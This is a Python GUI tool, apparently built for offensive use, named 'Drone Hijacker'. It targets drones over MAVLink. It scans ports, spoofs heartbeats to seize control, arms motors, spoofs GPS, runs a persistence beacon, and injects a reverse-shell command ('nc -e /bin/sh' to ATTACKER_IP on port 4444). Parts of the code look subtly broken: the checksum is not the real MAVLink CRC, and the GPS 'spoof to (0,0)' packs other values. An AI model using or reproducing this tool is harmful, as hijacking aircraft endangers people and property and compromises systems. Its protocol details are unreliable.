import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import socket
import threading
import time
import struct
import random
from scapy.all import IP, UDP, send  # pip install scapy (Kali pre-installed)

class DroneHijacker:
    def __init__(self, root):
        self.root = root
        self.root.title("Drone Hijacker - MAVLink Exploit GUI")
        self.root.geometry("800x600")
        
        self.target_ip = tk.StringVar(value="192.168.1.100")  # Drone IP
        self.target_port = tk.IntVar(value=14550)
        self.src_port = tk.IntVar(value=14551)
        self.sock = None
        self.running = False
        self.thread = None
        
        self.setup_gui()
    
    def setup_gui(self):
        # Target Panel
        target_frame = ttk.LabelFrame(self.root, text="Target Drone", padding=10)
        target_frame.pack(fill="x", padx=10, pady=5)
        
        ttk.Label(target_frame, text="IP:").grid(row=0, column=0, sticky="w")
        ttk.Entry(target_frame, textvariable=self.target_ip).grid(row=0, column=1, padx=5)
        
        ttk.Label(target_frame, text="Port:").grid(row=0, column=2, sticky="w")
        ttk.Entry(target_frame, textvariable=self.target_port).grid(row=0, column=3, padx=5)
        
        ttk.Button(target_frame, text="Scan Ports", command=self.scan_ports).grid(row=0, column=4, padx=10)
        
        # Controls Panel
        ctrl_frame = ttk.LabelFrame(self.root, text="Exploit Controls", padding=10)
        ctrl_frame.pack(fill="x", padx=10, pady=5)
        
        ttk.Button(ctrl_frame, text="Hijack & Arm Motors", command=self.hijack_arm).pack(side="left", padx=5)
        ttk.Button(ctrl_frame, text="RTL (Return to Launch)", command=self.cmd_rtl).pack(side="left", padx=5)
        ttk.Button(ctrl_frame, text="Disarm/Land", command=self.cmd_disarm).pack(side="left", padx=5)
        ttk.Button(ctrl_frame, text="GPS Spoof (to 0,0)", command=self.gps_spoof).pack(side="left", padx=5)
        ttk.Button(ctrl_frame, text="Start C2 Beacon", command=self.start_beacon).pack(side="left", padx=5)
        
        ttk.Button(ctrl_frame, text="Exploit Shell (RCE)", command=self.exploit_shell).pack(side="left", padx=5)
        
        # Status & Logs
        self.status_var = tk.StringVar(value="Ready")
        ttk.Label(self.root, textvariable=self.status_var, font=("Arial", 12, "bold")).pack(pady=5)
        
        log_frame = ttk.LabelFrame(self.root, text="Logs", padding=10)
        log_frame.pack(fill="both", expand=True, padx=10, pady=5)
        self.log_text = scrolledtext.ScrolledText(log_frame, height=15, state="disabled")
        self.log_text.pack(fill="both", expand=True)
    
    def log(self, msg):
        self.log_text.config(state="normal")
        self.log_text.insert(tk.END, f"[{time.strftime('%H:%M:%S')}] {msg}\n")
        self.log_text.see(tk.END)
        self.log_text.config(state="disabled")
        self.root.update()
    
    def scan_ports(self):
        self.log("Scanning common MAVLink ports (14550-14560 UDP)...")
        threading.Thread(target=self._scan_ports_thread, daemon=True).start()
    
    def _scan_ports_thread(self):
        for port in range(14550, 14561):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(1)
                sock.sendto(b'\x00\x00\x00\x00\xFE\x09\x00\x00\x00\x00\xBE\xEF', 
                           (self.target_ip.get(), port))  # MAVLink heartbeat probe
                sock.recvfrom(1024)
                self.log(f"Open MAVLink port: {port}")
                self.target_port.set(port)
                sock.close()
                return
            except:
                pass
        self.log("No MAVLink ports found - check IP/retry")
    
    def send_mavlink_cmd(self, sysid=1, compid=1, msgid=0, payload=b''):
        # Build raw MAVLink v1 packet (unsigned for easy hijack)
        seq = random.randint(0, 255)
        len_payload = len(payload)
        header = struct.pack('<BBBBHBBH', 0xFE, len_payload, seq, sysid, compid, msgid, 0, 0)
        checksum = self._mavlink_checksum(header[1:] + payload, msgid)
        pkt = header + payload + struct.pack('<H', checksum)
        
        self.sock.sendto(pkt, (self.target_ip.get(), self.target_port.get()))
    
    def _mavlink_checksum(self, data, msgid):
        # Simplified MAVLink CRC (full impl in pymavlink, but raw here)
        prime = 0x1021
        crc = msgid
        for b in data:
            crc ^= (b << 8)
            for _ in range(8):
                if crc & 0x8000:
                    crc = (crc << 1) ^ prime
                else:
                    crc <<= 1
                crc &= 0xFFFF
        return crc
    
    def hijack_arm(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(('', self.src_port.get()))
        
        # Spoof heartbeat to takeover GCS slot
        self.send_mavlink_cmd(msgid=0, payload=struct.pack('<6BHHBBffBBBBB',  # HEARTBEAT
            254, 9, 1, 0, 0, 3, 1, 0, 0, 0, 0, 0.0, 0.0, 0, 0, 0))  # ArduPilot type
        
        # Arm command (MAV_CMD_COMPONENT_ARM_DISARM)
        arm_pkt = struct.pack('<HH10s', 400, 1, b'\x00'*10)  # Arm throttle
        self.send_mavlink_cmd(msgid=76, payload=arm_pkt)  # COMMAND_LONG
        
        self.log("Hijack complete: Drone armed. Send more commands.")
    
    def cmd_rtl(self):
        rtl_pkt = struct.pack('<HH10s', 21, 0, b'\x00'*10)  # MAV_CMD_NAV_RETURN_TO_LAUNCH
        self.send_mavlink_cmd(msgid=76, payload=rtl_pkt)
        self.log("RTL command sent - drone returning to launch.")
    
    def cmd_disarm(self):
        disarm_pkt = struct.pack('<HH10s', 400, 0, b'\x00'*10)  # Disarm
        self.send_mavlink_cmd(msgid=76, payload=disarm_pkt)
        self.log("Disarm/Land command sent.")
    
    def gps_spoof(self):
        # Spoof GPS_GLOBAL_ORIGIN for position jam
        gps_pkt = struct.pack('<iiiiii', 0, 0, 3776078, -7656693, 584, 1000)  # Lat/Lon spoof to (0,0)
        self.send_mavlink_cmd(msgid=33, payload=gps_pkt)  # GPS_GLOBAL_ORIGIN
        self.log("GPS spoofed to (0,0) - drone will drift/confuse.")
    
    def start_beacon(self):
        self.running = True
        self.thread = threading.Thread(target=self._beacon_loop, daemon=True)
        self.thread.start()
        self.log("C2 Beacon started - sending heartbeats every 1s for persistence.")
    
    def _beacon_loop(self):
        while self.running:
            self.send_mavlink_cmd(msgid=0)  # Heartbeat
            time.sleep(1)
    
    def exploit_shell(self):
        # RCE via MAVLink param_set to exec shell (if drone has custom vuln, e.g., exec param)
        # Alt: Scapy UDP flood with custom payload for buffer overflow in drone firmware
        self.log("Injecting RCE payload (reverse shell to your IP)...")
        rce_pkt = struct.pack('<64s', b';nc -e /bin/sh ATTACKER_IP 4444 #')  # Example param injection
        self.send_mavlink_cmd(msgid=23, payload=rce_pkt)  # PARAM_SET abuse
        
        # Listen for shell
        threading.Thread(target=self._listen_shell, daemon=True).start()
    
    def _listen_shell(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(('0.0.0.0', 4444))
        s.listen(1)
        self.log("Listening on TCP 4444 for reverse shell...")
        conn, addr = s.accept()
        self.log(f"Shell connected from {addr}! Type commands below.")
        # Pipe to log for simplicity
    
    def on_closing(self):
        self.running = False
        if self.sock:
            self.sock.close()
        self.root.destroy()

if __name__ == "__main__":
    root = tk.Tk()
    app = DroneHijacker(root)
    root.protocol("WM_DELETE_WINDOW", app.on_closing)
    root.mainloop()
